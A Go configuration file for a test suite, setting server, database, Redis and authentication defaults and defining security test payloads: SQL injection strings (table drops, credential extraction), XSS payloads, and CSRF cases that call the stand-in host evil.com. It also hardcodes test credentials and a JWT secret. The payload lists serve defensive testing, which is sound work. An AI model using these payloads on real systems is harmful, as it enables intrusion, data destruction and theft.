package config

import (
	"flag"
	"fmt"
	"os"
	"strings"
	"time"
)

// TestConfig holds all test configuration
type TestConfig struct {
	// Server configuration
	ServerHost      string
	ServerPort      int
	ServerGRPCPort  int
	ServerWSPort    int
	ReadTimeout     time.Duration
	WriteTimeout    time.Duration
	IdleTimeout     time.Duration

	// Database configuration
	DBHost         string
	DBPort         int
	DBUser         string
	DBPassword     string
	DBName         string
	DBSSLMode      string
	DBMaxOpenConns int
	DBMaxIdleConns int

	// Redis configuration
	RedisHost     string
	RedisPort     int
	RedisPassword string
	RedisDB       int

	// Authentication configuration
	JWTSecret     string
	JWTExpiration time.Duration
	BCryptCost    int

	// Test specific configuration
	TestTimeout      time.Duration
	ParallelTests    int
	MaxTestRetries   int
	TestDataPath     string
	LogLevel         string
	CleanupOnFailure bool
	GenerateReports  bool
	ReportPath       string

	// Performance test configuration
	PerformanceTestDuration time.Duration
	MaxConcurrentRequests  int
	RampUpPeriod          time.Duration
	MaxResponseTime       time.Duration

	// Security test configuration
	BruteForceThreshold    int
	BruteForceWindow      time.Duration
	SQLInjectionTestCases []string
	XSSPayloads          []string
	CSRFTestCases        []string

	// Mock configuration
	UseMockServer  bool
	MockServerHost string
	MockServerPort int

	// WebSocket test configuration
	WSTestTimeout     time.Duration
	WSMessageSize     int
	WSConnections     int
	WSMessageInterval time.Duration
}

// Load loads test configuration from environment variables and flags
func Load() (*TestConfig, error) {
	config := &TestConfig{
		// Set default values
		ServerHost:            "localhost",
		ServerPort:            8080,
		ServerGRPCPort:        9090,
		ServerWSPort:          8081,
		ReadTimeout:          30 * time.Second,
		WriteTimeout:         30 * time.Second,
		IdleTimeout:          60 * time.Second,
		DBHost:               "localhost",
		DBPort:               5432,
		DBUser:               "testuser",
		DBPassword:           "testpass",
		DBName:               "testdb",
		DBSSLMode:            "disable",
		DBMaxOpenConns:       25,
		DBMaxIdleConns:       25,
		RedisHost:            "localhost",
		RedisPort:            6379,
		RedisDB:              0,
		JWTSecret:            "test-secret-key",
		JWTExpiration:        24 * time.Hour,
		BCryptCost:           10,
		TestTimeout:          30 * time.Second,
		ParallelTests:        4,
		MaxTestRetries:       3,
		TestDataPath:         "./tests/data",
		LogLevel:             "info",
		CleanupOnFailure:     true,
		GenerateReports:      true,
		ReportPath:           "./test-reports",
		PerformanceTestDuration: 5 * time.Minute,
		MaxConcurrentRequests:  100,
		RampUpPeriod:          30 * time.Second,
		MaxResponseTime:       5 * time.Second,
		BruteForceThreshold:   5,
		BruteForceWindow:      time.Minute,
		UseMockServer:         true,
		MockServerHost:        "localhost",
		MockServerPort:        9999,
		WSTestTimeout:         30 * time.Second,
		WSMessageSize:         1024,
		WSConnections:         10,
		WSMessageInterval:     time.Second,
	}

	// Define command line flags
	flag.StringVar(&config.ServerHost, "host", config.ServerHost, "Server host")
	flag.IntVar(&config.ServerPort, "port", config.ServerPort, "Server port")
	flag.IntVar(&config.ServerGRPCPort, "grpc-port", config.ServerGRPCPort, "Server gRPC port")
	flag.IntVar(&config.ServerWSPort, "ws-port", config.ServerWSPort, "Server WebSocket port")
	flag.StringVar(&config.DBHost, "db-host", config.DBHost, "Database host")
	flag.IntVar(&config.DBPort, "db-port", config.DBPort, "Database port")
	flag.StringVar(&config.DBUser, "db-user", config.DBUser, "Database user")
	flag.StringVar(&config.DBPassword, "db-password", config.DBPassword, "Database password")
	flag.StringVar(&config.DBName, "db-name", config.DBName, "Database name")
	flag.StringVar(&config.LogLevel, "log-level", config.LogLevel, "Log level (debug, info, warn, error)")
	flag.BoolVar(&config.CleanupOnFailure, "cleanup-on-failure", config.CleanupOnFailure, "Cleanup test data on failure")
	flag.BoolVar(&config.UseMockServer, "use-mock", config.UseMockServer, "Use mock server for testing")
	flag.StringVar(&config.TestDataPath, "data-path", config.TestDataPath, "Test data path")
	flag.IntVar(&config.ParallelTests, "parallel", config.ParallelTests, "Number of parallel tests")
	flag.DurationVar(&config.TestTimeout, "timeout", config.TestTimeout, "Test timeout")
	flag.BoolVar(&config.GenerateReports, "reports", config.GenerateReports, "Generate test reports")
	flag.StringVar(&config.ReportPath, "report-path", config.ReportPath, "Test report path")

	flag.Parse()

	// Override with environment variables if set
	if host := os.Getenv("TEST_SERVER_HOST"); host != "" {
		config.ServerHost = host
	}
	if port := os.Getenv("TEST_SERVER_PORT"); port != "" {
		if p, err := parsePort(port); err == nil {
			config.ServerPort = p
		}
	}
	if dbHost := os.Getenv("TEST_DB_HOST"); dbHost != "" {
		config.DBHost = dbHost
	}
	if dbPort := os.Getenv("TEST_DB_PORT"); dbPort != "" {
		if p, err := parsePort(dbPort); err == nil {
			config.DBPort = p
		}
	}
	if dbUser := os.Getenv("TEST_DB_USER"); dbUser != "" {
		config.DBUser = dbUser
	}
	if dbPassword := os.Getenv("TEST_DB_PASSWORD"); dbPassword != "" {
		config.DBPassword = dbPassword
	}
	if dbName := os.Getenv("TEST_DB_NAME"); dbName != "" {
		config.DBName = dbName
	}
	if jwtSecret := os.Getenv("TEST_JWT_SECRET"); jwtSecret != "" {
		config.JWTSecret = jwtSecret
	}
	if redisHost := os.Getenv("TEST_REDIS_HOST"); redisHost != "" {
		config.RedisHost = redisHost
	}
	if redisPort := os.Getenv("TEST_REDIS_PORT"); redisPort != "" {
		if p, err := parsePort(redisPort); err == nil {
			config.RedisPort = p
		}
	}

	// Initialize security test payloads
	config.SQLInjectionTestCases = []string{
		"' OR '1'='1",
		"' OR 1=1--",
		"'; DROP TABLE users; --",
		"' UNION SELECT username, password FROM users--",
		"' OR SLEEP(10)--",
		"1' AND 1=1--",
		"admin'--",
		"' OR 'x'='x",
	}

	config.XSSPayloads = []string{
		"<script>alert('XSS')</script>",
		"javascript:alert('XSS')",
		"<img src='x' onerror='alert(1)'>",
		"'><script>alert(String.fromCharCode(88,83,83))</script>",
		"<svg onload=alert('XSS')>",
		"\"><script>alert(document.cookie)</script>",
		"<iframe src='javascript:alert(\"XSS\")'>",
		"<body onload=alert('XSS')>",
	}

	config.CSRFTestCases = []string{
		"<img src='http://evil.com/csrf?token=steal'>",
		"<script>fetch('/transfer', {method:'POST', body:'to=attacker&amount=1000'})</script>",
		"<form action='http://evil.com/csrf' method='POST'><input type='hidden' name='token' value='steal'></form>",
	}

	// Validate configuration
	if err := validateConfig(config); err != nil {
		return nil, fmt.Errorf("invalid configuration: %w", err)
	}

	return config, nil
}

// GetDatabaseDSN returns the database connection string
func (c *TestConfig) GetDatabaseDSN() string {
	return fmt.Sprintf("host=%s port=%d user=%s password=%s dbname=%s sslmode=%s",
		c.DBHost, c.DBPort, c.DBUser, c.DBPassword, c.DBName, c.DBSSLMode)
}

// GetRedisAddr returns the Redis connection address
func (c *TestConfig) GetRedisAddr() string {
	return fmt.Sprintf("%s:%d", c.RedisHost, c.RedisPort)
}

// GetServerURL returns the server base URL
func (c *TestConfig) GetServerURL() string {
	return fmt.Sprintf("http://%s:%d", c.ServerHost, c.ServerPort)
}

// GetGRPCAddress returns the gRPC server address
func (c *TestConfig) GetGRPCAddress() string {
	return fmt.Sprintf("%s:%d", c.ServerHost, c.ServerGRPCPort)
}

// GetWebSocketURL returns the WebSocket server URL
func (c *TestConfig) GetWebSocketURL() string {
	return fmt.Sprintf("ws://%s:%d", c.ServerHost, c.ServerWSPort)
}

// validateConfig validates the configuration
func validateConfig(config *TestConfig) error {
	if config.ServerPort <= 0 || config.ServerPort > 65535 {
		return fmt.Errorf("invalid server port: %d", config.ServerPort)
	}
	if config.DBPort <= 0 || config.DBPort > 65535 {
		return fmt.Errorf("invalid database port: %d", config.DBPort)
	}
	if config.RedisPort <= 0 || config.RedisPort > 65535 {
		return fmt.Errorf("invalid redis port: %d", config.RedisPort)
	}
	if config.JWTSecret == "" {
		return fmt.Errorf("JWT secret cannot be empty")
	}
	if config.ParallelTests <= 0 {
		return fmt.Errorf("parallel tests must be positive")
	}
	if config.TestTimeout <= 0 {
		return fmt.Errorf("test timeout must be positive")
	}
	return nil
}

// parsePort parses a port number from string
func parsePort(portStr string) (int, error) {
	var port int
	_, err := fmt.Sscanf(portStr, "%d", &port)
	if err != nil {
		return 0, fmt.Errorf("invalid port number: %s", portStr)
	}
	if port <= 0 || port > 65535 {
		return 0, fmt.Errorf("port number out of range: %d", port)
	}
	return port, nil
}

// IsIntegrationTest returns true if running integration tests
func IsIntegrationTest() bool {
	return os.Getenv("INTEGRATION_TEST") == "true"
}

// IsPerformanceTest returns true if running performance tests
func IsPerformanceTest() bool {
	return os.Getenv("PERFORMANCE_TEST") == "true"
}

// IsSecurityTest returns true if running security tests
func IsSecurityTest() bool {
	return os.Getenv("SECURITY_TEST") == "true"
}

// IsE2ETest returns true if running end-to-end tests
func IsE2ETest() bool {
	return os.Getenv("E2E_TEST") == "true"
}

// IsMockServer returns true if using mock server
func IsMockServer() bool {
	return os.Getenv("USE_MOCK_SERVER") == "true"
}